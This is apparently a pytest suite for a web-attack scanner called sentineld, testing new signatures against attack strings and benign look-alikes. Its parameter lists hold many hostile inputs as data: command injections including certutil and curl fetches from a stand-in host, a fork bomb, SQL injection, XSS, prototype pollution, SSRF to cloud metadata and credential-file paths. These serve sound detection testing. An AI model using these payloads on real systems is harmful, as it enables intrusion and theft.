"""Attack forms added after 1.3.0, each next to ordinary text that resembles it."""
import base64
import time

import pytest

from sentineld import Severity, scan_payload, scan_request


def found(value, minimum=Severity.MEDIUM):
    return {(f.category, f.technique) for f in scan_payload(value) if f.severity >= minimum}


@pytest.mark.parametrize("value, category, technique", [
    ('data=O:4:"Shop":1:{s:4:"path";s:3:"x.y";}', "deser", "php_object"),
    ("state=rO0ABXNyABFqYXZhLnV0aWwu", "deser", "java_object"),
    ("org.example.InvokerTransformer", "deser", "java_object"),
    ("org.apache.commons.collections4.functors.ForClosure", "deser", "java_object"),
    ("class.module.classLoader.defaultAssertionStatus", "deser", "java_class"),
    ('{"run":"_$$ND_FUNC$$_function(){}"}', "deser", "node_function"),
    ("/api?__proto__[admin]=1", "proto", "prototype_pollution"),
    ("/api?a[constructor][prototype][admin]=1", "proto", "prototype_pollution"),
    ('{"__proto__": {"admin": true}}', "proto", "prototype_pollution"),
    ("host=x w'h'oami", "cmdi", "split_command"),
    ('q=c""url http://a.example', "cmdi", "split_command"),
    (r"q=wh\oami", "cmdi", "split_command"),
    ("file=/???/??t", "cmdi", "shell_glob"),
    ("cat /e*/hostname", "cmdi", "shell_glob"),
    ("a=<(curl http://a.example)", "cmdi", "shell_construct"),
    ("x(){ x|x& };x", "cmdi", "shell_construct"),
    ("q=for /f %i in ('dir') do echo %i", "cmdi", "windows_command"),
    ("certutil -urlcache -f http://a.example/a a", "cmdi", "windows_command"),
    ('Content-Disposition: form-data; name="f"; filename="photo.php.jpg"', "cmdi", "script_upload"),
    ("id=1' and email like email--", "sqli", "blind_condition"),
    ("id=1' or json_valid(id)--", "sqli", "blind_condition"),
    ("id=lo_import('/tmp/a')", "sqli", "server_functions"),
    ("<x:script xmlns:x='a'>", "xss", "script_tag"),
    ("q=%2BADw-script%2BAD4-", "xss", "script_tag"),
    ('q=window["alert"](1)', "xss", "indirect_call"),
    ("q=[].map.call`${alert}1`", "xss", "indirect_call"),
    ('<meta http-equiv="refresh" content="0;url=//a.example">', "xss", "html_injection"),
    ("/.kube/config", "traversal", "private_file"),
    ("/old/site.sql.gz", "traversal", "private_file"),
    ("/view?page=http://192.0.2.7/a.php", "traversal", "remote_include"),
    ("u=http://host.docker.internal:2375/", "ssrf", "internal_name"),
    ("n=@{[system 'id']}", "ssti", "template_expr"),
    ("u=ali)(|(uid=*", "ldap", "filter_injection"),
    ("q=a%0d%0aGET /admin HTTP/1.1", "crlf", "protocol_injection"),
    ("to=a%0d%0aRCPT TO:<b@example.com>", "crlf", "protocol_injection"),
    ("m=x%0d%0aK7 SEARCH ALL", "crlf", "protocol_injection"),
    ("m=x%0aRETR 4", "crlf", "protocol_injection"),
    ("run=shell_exec(ls)", "cmdi", "code_execution"),
    ("('ex'.'ec')('id')", "cmdi", "code_execution"),
    ("p=$fn(7)", "cmdi", "code_execution"),
    ("p=<?=1?>", "cmdi", "code_execution"),
    ("p=require('child_process').spawn('x')", "cmdi", "code_execution"),
    ("host=a; kubectl get pods", "cmdi", "chained_tool"),
    ("n=;gcc -wrapper bash,-c,ls a.c", "cmdi", "chained_tool"),
    ("java.net.URLClassLoader", "deser", "java_class"),
    ("com.opensymphony.xwork2.ActionContext=1", "deser", "java_class"),
    ("org.example.functors.WhileClosure", "deser", "java_object"),
    ("cart[__proto__][admin]=1", "proto", "prototype_pollution"),
    ("c=__proto__.admin=1", "proto", "prototype_pollution"),
    ("u=http://167838211/", "ssrf", "obfuscated_address"),
    ("u=http://10.66051/", "ssrf", "obfuscated_address"),
    ("u=http://169\u3002254\u3002169\u3002254/", "ssrf", "cloud_metadata"),
    ("u=app.localtest.me/", "ssrf", "internal_name"),
    ("/proc/interrupts", "traversal", "sensitive_file"),
    ("/.junie/rules.md", "traversal", "private_file"),
    ("f=ssh2.exec://a:b@192.0.2.7/ls", "traversal", "stream_wrapper"),
    ("n=@{[ucfirst 'a']}", "ssti", "template_expr"),
    ("xp_cmdshell", "sqli", "sql_functions"),
    ("id=sleep(30 div 6)", "sqli", "sql_functions"),
    ("""q='{"a": 1}' -> 'a'""", "sqli", "blind_condition"),
    ("q=x' or 12<34", "sqli", "blind_condition"),
])
def test_attack(value, category, technique):
    assert (category, technique) in found(value)


@pytest.mark.parametrize("value", [
    "rock'n'roll at the 'cat' cafe",
    "Türkiye’nin en iyi ‘kafe’ ve ‘bar’ listesi",
    "«Merhaba» dedi, ‹sonra› gitti",
    "I like it, and you like tea",
    "if the file does exist we echo it",
    "for 5% in (cash) discounts",
    "Is it /home/a or /home/b?",
    "why??/because",
    "class loader and prototype chain, explained",
    "const o = { constructor: Foo, prototype: null }",
    "Our base price is 10; meta description is empty",
    "window[key](value)",
    "see ~/.ssh/config or .vscode/settings.json for details",
    "/docs/sql/intro",
    "/files/report.pdf?from=http://192.0.2.7/report.pdf",
    'filename="phpinfo-notes.txt"',
    "Total: 15::30",
    "invoke the expression later",
    "o:12, x:4",
    "What does eval() do, and why is system(1) different?",
    "const make = new Function('a', 'return a')",
    "java.util.ArrayList",
    "How does java.lang.reflect.Method work?",
    "He owns 3 (of 4) $items",
    "fish; make sure to salt it",
    "cats | docker",
    "http://example.com/12345678",
    "http://192.0.2.7/",
    "Room A7\nsearch the shelf",
    "5 or 6 kg, not 7",
    "aW4gdGhpcyB0ZXh0IG5vdGhpbmcgaXMgd3Jvbmc=",
])
def test_ordinary_text(value):
    assert found(value) == set()


def test_split_words_that_are_no_command_are_left_alone():
    assert not any(t == "split_command" for _, t in found("d'a'n o''clock \"a\"b", Severity.INFO))


@pytest.mark.parametrize("name", ["InvokerTransformer", "processbuilder", "java.lang.Runtime"])
@pytest.mark.parametrize("before", ["", "x", "xy"])
def test_class_name_inside_base64(name, before):
    text = base64.b64encode((before + name + " and more").encode()).decode()
    assert ("deser", "java_encoded") in found("data=" + text)


def test_upload_named_in_a_header():
    def techniques(header, name):
        return {f.technique for f in scan_request("POST", "/upload", {header: name})}
    for header in ("X-Filename", "X-File-Name", "x_filename", "X.Filename"):
        assert "script_upload" in techniques(header, "shell.php5")
    assert "script_upload" not in techniques("X-Filename", "report.pdf")
    assert "script_upload" not in techniques("X-Title", "shell.php5")


def test_upload_is_seen_in_a_request_body():
    body = '--b\r\nContent-Disposition: form-data; name="f"; filename="a.phtml"\r\n\r\nhi\r\n--b--'
    assert "script_upload" in {f.technique for f in scan_request("POST", "/upload", {}, body)}


@pytest.mark.parametrize("unit", [
    "a'b'", "a''", "w\\", "a$@", "/??/", "cat /a", "/a/", "a/", "a.sql", "=a/", "<(cat ", "{cat,a", "a(){a|", "a(){",
    "for %a in ", "if exist a ", "powershell a ", 'filename="a', 'filename="a.php ', "=http://192.0.2.7/a.", "' and a ",
    "' and a like ", "’ or ", "=a)&(", "<a:script", "adw-", "<meta ", "<style>", "[](", "!![]", "window[", "@{[a",
    "iif( ", "\nget a ", "\na ", 'o:1:"a', "=ro0ab", "__proto__", "?__proto__", "constructor.prototype",
    "=eval(a", "('a'.'b')", "<?", "=$a[b]", "=$a(", "require('child_process')", "; docker a", ";docker ", " -wrapper a", "java.net.a.",
    "java.a.b.c.", "=__proto__.a", "://1.2.3456", "a.lvh.me", "//a@", "\na1 search", "@{[a]", "=@{[", "}' ->", "' or 1", "sleep(1 ",
])
def test_hostile_input_cannot_stall_the_new_signatures(unit):
    start = time.perf_counter()
    scan_payload(unit * (100_000 // len(unit)))
    assert time.perf_counter() - start < 2
